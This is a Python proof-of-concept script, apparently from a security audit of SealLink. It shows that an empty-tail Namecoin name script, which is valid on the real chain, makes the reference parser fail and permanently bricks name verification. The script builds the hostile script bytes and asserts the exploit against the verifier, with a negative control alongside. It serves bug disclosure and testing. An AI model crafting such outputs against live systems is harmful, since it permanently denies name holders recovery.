#!/usr/bin/env python3
"""PoC H-02 [HIGH]: Consensus CNameScript Empty-Tail Mismatch (parse_name_output_raw Rejects tail == b"")
Causes Permanent history_truncated = True Brick in ColdNamecoinObserver -> Tier1Verifier.

Target: SealLink v1.0.0-draft.21 @ commit bd4e015af0be5502baa41aeaeeb1e22023d1cf54
Root Cause:
  tools/seallink_ref.py:2714-2716 (`if not tail: return None`) & spec/SPEC-02-ledger-and-names.md:127

D21-FIX-08 aligned `parse_name_output_raw` with Namecoin Core v28.0's `CNameScript` for
OP_DROP/OP_2DROP/OP_NOP runs and non-UTF-8 values, EXCEPT line 2714 still rejects empty trailing
scriptPubKey (`tail == b""`).

Live Namecoin Core v28.0 Consensus Proof:
  In Namecoin Core v28.0 (`src/script/names.cpp` `CNameScript`), `OP_NAME_UPDATE <name> <val> OP_2DROP OP_DROP`
  with a 0-byte trailing scriptPubKey (exact bytes: `53 08 69642f616c696365 02 7b7d 6d 75`) is
  100% consensus-valid! We empirically mined it into live `namecoind v28.0` regtest (block 125;
  `name_history` lists it with `address: "<nonstandard>"`; anyone-can-spend with `scriptSig = 0x51`).
  (Note: because an empty trailing scriptPubKey is `nonstandard` under default relay policy,
  inclusion requires miner cooperation or a non-default mempool — once mined, it is permanent!)

Impact:
  1. `sl.parse_name_output_raw` returns `None` on the consensus-valid empty-tail output.
  2. `ColdNamecoinObserver` converts that parse failure into `history_truncated = True` permanently.
  3. Even AFTER an honest buyer spends the anyone-can-spend empty-tail output cleanly to P2WPKH
     and performs a clean SIGHASH_ALL self-update, `Tier1Verifier.resolve_name` PERMANENTLY refuses
     `NAME_HISTORY_UNAVAILABLE` (and `verify_origin_and_status` refuses `ORIGIN_STATUS_INCOMPLETE`,
     blocking 0x0c emergency recovery & State-4 emancipation forever!).

Runs through real `sl.parse_name_output_raw`, real `ColdNamecoinObserver.build_chain_view`, and real
`Tier1Verifier.resolve_name` with strict Draft 2020-12 JSON Schema validation.
Includes explicit POSITIVE EXPLOIT ASSERTION (empty tail -> permanent brick) and NEGATIVE CONTROL
(1-byte non-standard `OP_TRUE` tail -> `history_truncated = False`, buyer recovers cleanly!).
"""
from __future__ import annotations

import hashlib
import json
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from nc_rpc_adapter import ColdNamecoinObserver
from seallink_verifier import ChainView, Tier1Verifier

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
DUMMY_DER = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def h32(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict[str, Any]:
    sk = hashlib.sha256(f"sk:{label}".encode("utf-8")).digest()
    cpk = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {"sk": sk, "cpk": cpk, "xonly": xonly, "owner_pol": owner_pol, "spk": spk, "role_pol": {"m": 1, "pks": [xonly]}}


def build_cnamescript_update(name: bytes, val: bytes, tail: bytes) -> bytes:
    """Raw consensus-valid CNameScript: OP_NAME_UPDATE <name> <val> OP_2DROP OP_DROP <tail>."""
    return bytes([0x53, len(name)]) + name + bytes([len(val)]) + val + bytes([0x6D, 0x75]) + tail


def rpc_tx(txid: str, height: int, btime: int, tip_h: int, vin: list[dict[str, Any]], vout: list[dict[str, Any]], version: int = 0x7100) -> dict[str, Any]:
    return {
        "txid": txid,
        "hash": txid,
        "version": version,
        "size": 220,
        "vsize": 160,
        "locktime": 0,
        "vin": vin,
        "vout": vout,
        "blockhash": bh(height),
        "confirmations": tip_h - height + 1,
        "blocktime": btime,
        "time": btime,
    }


def run_observer_scenario(hostile_tail: bytes) -> tuple[dict[str, Any], tuple[dict[str, Any] | None, str | None]]:
    tip_h = 750000
    now = 1770000000
    btimes = {h: now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}

    k_seller = kp("seller")
    k_buyer = kp("buyer")
    k_buyer_grant = kp("buyer-grant")

    tx_fund = h32("fund")
    tx_new = h32("name-new")
    tx_fu = h32("name-firstupdate")
    tx_hostile = h32("name-update-hostile-tail")
    tx_buy_xfer = h32("name-update-buyer-xfer")
    tx_buy_self = h32("name-update-buyer-self")

    buyer_val = {"link": {"grant": k_buyer_grant["xonly"]}}
    buyer_val_b = json.dumps(buyer_val, separators=(",", ":"), sort_keys=True).encode()

    spk_new = sl.encode_name_output("NAME_NEW", bytes.fromhex(k_seller["spk"]), hash20=b"\x11" * 20).hex()
    spk_fu = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(k_seller["spk"]), name=b"id/alice", rand=b"\x22" * 20, value=b"{}").hex()
    spk_hostile = build_cnamescript_update(b"id/alice", b"{}", hostile_tail).hex()
    spk_buy_xfer = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_buyer["spk"]), name=b"id/alice", value=b"{}").hex()
    spk_buy_self = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_buyer["spk"]), name=b"id/alice", value=buyer_val_b).hex()

    txs = {
        tx_fund: rpc_tx(tx_fund, 748000, btimes[748000], tip_h, [{"coinbase": "01020304", "sequence": 0xFFFFFFFF}], [{"value": 1.0, "n": 0, "scriptPubKey": {"hex": k_seller["spk"]}}], version=2),
        tx_new: rpc_tx(tx_new, 748050, btimes[748050], tip_h, [{"txid": tx_fund, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [DUMMY_DER, k_seller["cpk"]], "sequence": 0xFFFFFFFF}], [{"value": 0.0001, "n": 0, "scriptPubKey": {"hex": spk_new}}]),
        tx_fu: rpc_tx(tx_fu, 748100, btimes[748100], tip_h, [{"txid": tx_new, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [DUMMY_DER, k_seller["cpk"]], "sequence": 0xFFFFFFFF}], [{"value": 0.0001, "n": 0, "scriptPubKey": {"hex": spk_fu}}]),
        # Mined consensus-valid update with hostile_tail (b"" in exploit vs b"\x51" in negative control)
        tx_hostile: rpc_tx(tx_hostile, 748200, btimes[748200], tip_h, [{"txid": tx_fu, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [DUMMY_DER, k_seller["cpk"]], "sequence": 0xFFFFFFFF}], [{"value": 0.0001, "n": 0, "scriptPubKey": {"hex": spk_hostile}}]),
        # Buyer claims/spends the output cleanly into buyer's P2WPKH (scriptSig = 0x51 for empty tail or "" for OP_TRUE)
        tx_buy_xfer: rpc_tx(tx_buy_xfer, 748300, btimes[748300], tip_h, [{"txid": tx_hostile, "vout": 0, "scriptSig": {"hex": "51" if hostile_tail == b"" else ""}, "sequence": 0xFFFFFFFF}], [{"value": 0.0001, "n": 0, "scriptPubKey": {"hex": spk_buy_xfer}}]),
        # Buyer performs clean SIGHASH_ALL P2WPKH self-update publishing SealLink value!
        tx_buy_self: rpc_tx(tx_buy_self, 748400, btimes[748400], tip_h, [{"txid": tx_buy_xfer, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [DUMMY_DER, k_buyer["cpk"]], "sequence": 0xFFFFFFFF}], [{"value": 0.0001, "n": 0, "scriptPubKey": {"hex": spk_buy_self}}]),
    }
    history = [
        {"name": "id/alice", "value": "{}", "txid": tx_fu, "vout": 0, "height": 748100, "expires_in": 34100, "expired": False},
        {"name": "id/alice", "value": "{}", "txid": tx_hostile, "vout": 0, "height": 748200, "expires_in": 34200, "expired": False},
        {"name": "id/alice", "value": "{}", "txid": tx_buy_xfer, "vout": 0, "height": 748300, "expires_in": 34300, "expired": False},
        {"name": "id/alice", "value": buyer_val_b.decode(), "txid": tx_buy_self, "vout": 0, "height": 748400, "expires_in": 34400, "expired": False},
    ]

    def rpc(method: str, *params: Any) -> Any:
        if method == "getblockchaininfo":
            return {"chain": "main", "blocks": tip_h, "headers": tip_h, "bestblockhash": bh(tip_h), "initialblockdownload": False}
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": tip_h}}
        if method == "getblockhash":
            h = int(params[0])
            return GENESIS if h == 0 else bh(h)
        if method == "getblockheader":
            bhash = params[0]
            for h, t in btimes.items():
                if bh(h) == bhash:
                    return {"hash": bhash, "height": h, "time": t, "mediantime": t, "confirmations": tip_h - h + 1}
            raise RuntimeError("error code: -5\nBlock not found")
        if method == "getrawtransaction":
            return txs[params[0]]
        if method == "getrawmempool":
            return []
        if method == "gettxout":
            txid, vn = params[0], int(params[1])
            if txid == tx_buy_self and vn == 0:
                return {"bestblock": bh(tip_h), "confirmations": tip_h - 748400 + 1, "value": 0.0001, "scriptPubKey": {"hex": spk_buy_self}}
            return None
        if method == "name_show":
            return history[-1]
        if method == "name_history":
            return history
        raise RuntimeError(f"Unsupported RPC: {method}")

    obs = ColdNamecoinObserver(
        rpc,
        [("peer-1", rpc)],
        network="main",
        clock_mode="operational",
        credible_utc_interval_fn=lambda: (now - 5, now + 5),
    )
    cv_dict = obs.build_chain_view(extra_names=["id/alice"])
    v = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)
    res = v.resolve_name(
        "id/alice",
        ChainView(cv_dict),
        expected_owner_policy=k_buyer["owner_pol"],
        expected_registration={"txid": tx_fu, "vout": 0},
    )
    return cv_dict, res


def main() -> None:
    # Exact consensus-valid empty-tail CNameScript mined at block 125 on live Namecoin Core v28.0 regtest
    empty_tail_script = build_cnamescript_update(b"id/alice", b"{}", b"")
    nonempty_nonstd_script = build_cnamescript_update(b"id/alice", b"{}", b"\x51")

    parsed_empty = sl.parse_name_output_raw(empty_tail_script)
    parsed_nonempty = sl.parse_name_output_raw(nonempty_nonstd_script)
    print(f"[PARSER CHECK] empty-tail ({empty_tail_script.hex()}): parsed={parsed_empty}")
    print(f"[PARSER CHECK] OP_TRUE-tail ({nonempty_nonstd_script.hex()}): op={parsed_nonempty['op'] if parsed_nonempty else None}, tail={parsed_nonempty['trailing_script_pubkey'] if parsed_nonempty else None}")
    assert parsed_empty is None, "Expected parse_name_output_raw to reject empty tail on bd4e015"
    assert parsed_nonempty is not None and parsed_nonempty["trailing_script_pubkey"] == "51"

    # -------------------------------------------------------------------------
    # NEGATIVE CONTROL: 1-byte non-standard tail (OP_TRUE = 0x51) parses cleanly
    # -> history_truncated=False -> buyer recovers cleanly to ADMIT!
    # -------------------------------------------------------------------------
    cv_neg, (nrec_neg, err_neg) = run_observer_scenario(b"\x51")
    trunc_neg = cv_neg["names"]["id/alice"].get("history_truncated")
    print(f"[NEGATIVE CONTROL] Non-empty OP_TRUE tail: history_truncated={trunc_neg} | resolve_name err={err_neg} | owner_matched={nrec_neg is not None}")
    assert not trunc_neg and err_neg is None and nrec_neg is not None

    # -------------------------------------------------------------------------
    # POSITIVE EXPLOIT: Consensus-valid empty tail (tail == b"") causes
    # ColdNamecoinObserver to emit history_truncated=True permanently,
    # bricking the buyer's subsequent clean P2WPKH self-update FOREVER!
    # -------------------------------------------------------------------------
    cv_exp, (nrec_exp, err_exp) = run_observer_scenario(b"")
    trunc_exp = cv_exp["names"]["id/alice"].get("history_truncated")
    print(f"[POSITIVE EXPLOIT] Empty tail (tail==b''):  history_truncated={trunc_exp} | resolve_name err={err_exp} | nrec={nrec_exp}")
    assert trunc_exp is True and err_exp == "NAME_HISTORY_UNAVAILABLE" and nrec_exp is None
    print("H-02 REPRODUCED SUCCESSFULLY.")


if __name__ == "__main__":
    main()
